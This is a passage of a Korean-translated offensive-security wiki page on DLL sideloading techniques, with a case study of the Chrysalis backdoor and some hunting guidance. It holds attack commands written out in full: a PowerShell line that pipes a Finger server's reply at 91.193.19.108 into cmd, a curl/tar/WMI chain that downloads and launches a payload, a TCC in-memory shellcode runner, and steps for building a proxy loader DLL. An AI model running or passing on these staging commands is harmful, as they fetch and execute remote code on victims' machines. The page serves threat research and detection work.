* ShadowPad 복호화기는 TMP 블롭이 로더와 같은 위치에 있고, 매핑 후 파일을 0으로 덮어쓸 수 있도록 쓰기 가능해야 한다고 가정합니다. 페이로드가 로드될 때까지 디렉터리에 쓰기 권한을 유지하세요. 메모리에 로드된 후에는 OPSEC를 위해 TMP 파일을 안전하게 삭제할 수 있습니다.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>수정된 사이드로딩 호스트에 삽입된 페이로드

별도의 암호화된 블롭을 사용하는 사이드로딩 레이아웃과 달리, 이 변형은 XOR로 암호화된 셸코드를 **수정된 호스트 실행 파일 내부에** 저장합니다. 실행 파일이 인접한 로더 DLL을 사이드로딩하면, DLL은 삽입된 스테이지를 읽고 복호화한 다음 메모리에서 실행합니다. 두 파일이 모두 필요합니다. 수정된 실행 파일을 수정되지 않은 사본으로 바꾸면 삽입된 스테이지가 제거됩니다. 호스트가 원래 서명이나 해시를 유지한다고 가정하지 마세요.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS 스테이저 + 스테이징된 아카이브 사이드로딩 체인(Finger → tar/curl → WMI)

공격자는 DLL 사이드로딩에 LOLBAS를 결합해 디스크에 있는 사용자 지정 아티팩트가 신뢰된 EXE 옆의 악성 DLL뿐이도록 합니다.<sup>[[1]](#references)</sup>

- **원격 명령 로더(Finger):** 숨겨진 PowerShell이 `cmd.exe /c`를 실행하고 Finger 서버에서 명령을 가져와 `cmd`로 전달합니다.

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host`는 TCP/79 텍스트를 가져오고, `| cmd`는 서버 응답을 실행하므로 공격자는 서버 측에서 2차 단계를 교체할 수 있습니다.

- **내장된 다운로드/압축 해제:** 무해해 보이는 확장자를 가진 아카이브를 다운로드해 압축을 풀고, 사이드로딩 대상과 DLL을 임의의 `%LocalAppData%` 폴더에 준비합니다.

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L`은 진행 상황을 숨기고 리디렉션을 따릅니다. `tar -xf`는 Windows에 기본 포함된 tar를 사용합니다.

- **WMI/CIM 실행:** WMI를 통해 EXE를 시작하면 텔레메트리에는 CIM이 생성한 프로세스로 표시되며, 이 프로세스는 같은 위치의 DLL을 로드합니다.

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - 로컬 DLL을 우선 사용하는 바이너리(예: `intelbq.exe`, `nearby_share.exe`)에서 작동하며, 페이로드(예: Remcos)는 신뢰된 이름으로 실행됩니다.

- **헌팅:** `forfiles`에서 `/p`, `/m`, `/c`가 함께 나타나면 경고를 발생시키세요. 관리 스크립트 외에는 드문 조합입니다.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>사례 연구: NSIS 드로퍼 + Bitdefender Submission Wizard 사이드로딩(Chrysalis)

최근 Lotus Blossom 침입 사례에서는 신뢰할 수 있는 업데이트 체인을 악용해 NSIS 패키지 드로퍼를 전달했습니다. 이 드로퍼는 DLL 사이드로딩과 완전히 메모리 내에서 실행되는 페이로드를 준비했습니다.<sup>[[13]](#references)</sup>

공격 기법 흐름
- `update.exe`(NSIS)는 `%AppData%\Bluetooth`를 만들고 이를 **숨김**으로 표시한 뒤, 이름을 바꾼 Bitdefender Submission Wizard `BluetoothService.exe`, 악성 `log.dll`, 암호화된 블롭 `BluetoothService`를 저장한 다음 EXE를 실행합니다.
- 호스트 EXE는 `log.dll`을 가져오고 `LogInit`/`LogWrite`를 호출합니다. `LogInit`은 mmap 방식으로 블롭을 로드하고, `LogWrite`는 사용자 지정 LCG 기반 스트림으로 이를 복호화합니다(상수 **0x19660D** / **0x3C6EF35F**, 키 재료는 이전 해시에서 파생됨). 버퍼를 평문 셸코드로 덮어쓰고 임시 데이터를 해제한 뒤 해당 코드로 점프합니다.
- IAT를 사용하지 않기 위해 로더는 **FNV-1a 기준값 0x811C9DC5 + 소수 0x1000193**를 사용해 내보내기 이름을 해시한 다음, Murmur 스타일의 애벌랜치(**0x85EBCA6B**)를 적용하고 솔트가 추가된 대상 해시와 비교해 API를 확인합니다.

메인 셸코드(Chrysalis)
- 5회에 걸쳐 키 `gQ2JR&9;`로 덧셈/XOR/뺄셈을 반복해 PE와 유사한 메인 모듈을 복호화한 다음, `Kernel32.dll` → `GetProcAddress`를 동적으로 로드해 가져오기 확인을 마무리합니다.
- 문자별 비트 회전/XOR 변환을 사용해 런타임에 DLL 이름 문자열을 재구성한 다음, `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`을 로드합니다.
- 두 번째 확인기는 **PEB → InMemoryOrderModuleList**를 순회하고, 각 내보내기 테이블을 4바이트 블록 단위로 파싱해 Murmur 스타일 믹싱을 수행합니다. 해시를 찾지 못한 경우에만 `GetProcAddress`로 대체합니다.

내장 구성 및 C2
- 구성은 드롭된 `BluetoothService` 파일의 **오프셋 0x30808** (크기 **0x980**)에 있으며, 키 `qwhvb^435h&*7`로 RC4 복호화하면 C2 URL과 사용자 에이전트가 드러납니다.
- 비컨은 점으로 구분된 호스트 프로필을 만들고 태그 `4Q`를 앞에 붙인 다음, HTTPS를 통해 `HttpSendRequestA`를 호출하기 전에 키 `vAuig34%^325hGV`로 RC4 암호화합니다. 응답은 RC4로 복호화된 뒤 태그 분기(`4T` 셸, `4V` 프로세스 실행, `4W/4X` 파일 쓰기, `4Y` 읽기/유출, `4\\` 제거, `4` 드라이브/파일 열거 및 청크 전송 사례)에 따라 처리됩니다.
- 실행 모드는 CLI 인수에 따라 결정됩니다. 인수가 없으면 `-i`를 가리키도록 지속성(서비스/Run 키)을 설치하고, `-i`는 `-k`를 사용해 자신을 다시 실행하며, `-k`는 설치를 건너뛰고 페이로드를 실행합니다.

관찰된 대체 로더
- 동일한 침입에서 Tiny C Compiler를 드롭하고 `C:\ProgramData\USOShared\`에서 `svchost.exe -nostdlib -run conf.c`를 실행했으며, `libtcc.dll`도 같은 위치에 두었습니다. 공격자가 제공한 C 소스에는 셸코드가 포함되어 있었고, PE 파일을 디스크에 기록하지 않은 채 컴파일해 메모리에서 실행했습니다. 다음과 같이 재현할 수 있습니다:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- 이 TCC 기반 컴파일 및 실행 단계는 런타임에 `Wininet.dll`을 가져와 하드코딩된 URL에서 2단계 셸코드를 가져왔습니다. 컴파일러 실행으로 위장하는 유연한 로더입니다.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>내보내기 프록시 및 호스트 스레드 대기를 이용한 서명된 호스트 사이드로딩

일부 DLL 사이드로딩 체인에는 **안정성 개선**이 추가되어, 악성 DLL이 로드된 뒤 충돌하는 대신 정당한 호스트가 이후 단계가 정상적으로 로드될 때까지 실행 상태를 유지합니다.<sup>[[11]](#references)</sup>

관찰된 패턴
- 신뢰할 수 있는 EXE를 악성 DLL과 함께 두고, `version.dll`과 같이 예상되는 종속성 이름을 사용합니다.
- 악성 DLL은 예상되는 모든 내보내기를 실제 시스템 DLL(예: `%SystemRoot%\\System32\\version.dll`)로 **프록시 처리**하므로 가져오기 확인이 계속 성공하고 호스트 프로세스가 정상 작동합니다.
- 로드된 뒤 악성 DLL은 **호스트 진입점을 패치**해 메인 스레드가 종료되거나 프로세스를 끝내는 코드 경로를 실행하는 대신 무한 `Sleep` 루프에 빠지도록 합니다.
- 새 스레드가 실제 악성 작업을 수행합니다. 다음 단계 DLL 이름이나 경로를 복호화(RC4/XOR가 일반적)한 다음 `LoadLibrary`로 이를 실행합니다.

중요한 이유
- 일반적인 DLL 프록시 처리는 API 호환성을 유지하지만, 이후 단계가 실행될 만큼 호스트가 계속 살아 있으리라는 보장은 없습니다.
- 주 스레드를 `Sleep(INFINITE)`에서 대기시키는 것은 로더가 작업자 스레드에서 복호화, 스테이징 또는 네트워크 부트스트랩을 수행하는 동안 서명된 프로세스를 메모리에 상주시킬 수 있는 간단한 방법입니다.
- 의심스러운 `DllMain`만 찾으면, 호스트 진입점이 패치된 뒤 보조 스레드가 시작되고 나서 흥미로운 동작이 일어나는 이 패턴을 놓칠 수 있습니다.

최소 워크플로
1. 서명된 호스트 EXE를 복사하고 로컬 디렉터리에서 어떤 DLL을 로드하는지 확인합니다.
2. 동일한 함수를 내보내고 해당 함수를 정식 DLL로 전달하는 프록시 DLL을 빌드합니다.
3. `DllMain(DLL_PROCESS_ATTACH)`에서 작업자 스레드를 생성합니다.
4. 해당 스레드에서 호스트 진입점 또는 주 스레드 시작 루틴을 패치하여 `Sleep`을 반복 호출하도록 합니다.
5. 다음 단계 DLL의 이름/구성을 복호화한 다음 `LoadLibrary`를 호출하거나 페이로드를 수동 매핑합니다.

방어 관점의 주요 확인 사항
- 서명된 프로세스가 `version.dll` 또는 이와 유사한 흔한 라이브러리를 `System32` 대신 자체 애플리케이션 디렉터리에서 로드하는 경우.
- 이미지 로드 직후 프로세스 진입점에 적용되는 메모리 패치. 특히 `Sleep`/`SleepEx`로 리디렉션되는 점프/호출.
- 프록시 DLL이 생성한 스레드가 복호화된 이름을 가진 두 번째 DLL에 `LoadLibrary`를 즉시 호출하는 경우.
- `ProgramData`, `%TEMP%` 또는 압축 해제된 아카이브 경로처럼 쓰기 가능한 스테이징 디렉터리에 있는 공급업체 실행 파일 옆에 배치된 전체 내보내기 프록시 DLL.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Red Canary – 인텔리전스 인사이트: 2026년 1월](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - TPQMAssistant.exe를 이용한 권한 상승](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM 어시스턴트 UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL 하이재킹](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows의 DLL 하이재킹. 간단한 C 예제.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore, 유럽을 겨냥한 새로운 악성코드 배포](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – 해킹 가능성: DLL 하이재킹과 Windows 도우미 기능의 만남](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [개념 증명 – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals 프로세스 모니터](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – 디지털 도플갱어: Gh0st RAT를 배포하는 진화하는 사칭 캠페인의 해부](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – 이해관계의 수렴: 동남아시아 정부를 겨냥한 위협 클러스터 분석](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [체크포인트 리서치 – 잉크 드래곤 내부: 은밀한 공격 작전의 중계 네트워크와 내부 작동 방식 공개](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – 크리살리스 백도어: 로터스 블로섬 도구 모음 심층 분석](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL 하이재킹 체인](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – 이란 APT 그룹 스크리닝 서펜스의 2026년 첩보 활동 추적](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>` 요소](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>` 요소](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>` 요소](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>` 요소](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>` 요소](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>` 요소](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [체크포인트 리서치 – 빠르고 격렬하게: 이란 분쟁 중 님버스 맨티코어 작전](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – 작업 동작](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 앱 도메인 관리자](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062, 동남아시아 정부 기관 및 핵심 인프라를 표적으로 삼아](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Elastic Defend 9.5.0을 사용한 Windows DLL 검색 순서 하이재킹 재구성 및 탐지](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Native AOT로 네이티브 라이브러리 빌드하기](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native AOT를 사용한 네이티브 내보내기](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – 모듈 초기화 특성](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – 동적 링크 라이브러리 검색 순서](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE 형식](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – 정식 소프트웨어에 내장된 SectopRAT 변종의 정체를 밝히다](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – LIGHTSHOW 탈취하기 (1부)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – 플래시홀 작전](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – XAML 기반 .NET 로딩 프레임워크 NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET 리서치 – SlippyNunchucks가 Sogou 입력기의 브랜드 홍보 메커니즘을 악용](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [유닛 42 – QUIC 및 Covert: 동남아시아 정부를 표적으로 삼는 새로운 HTTP/3 기반 RAT](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
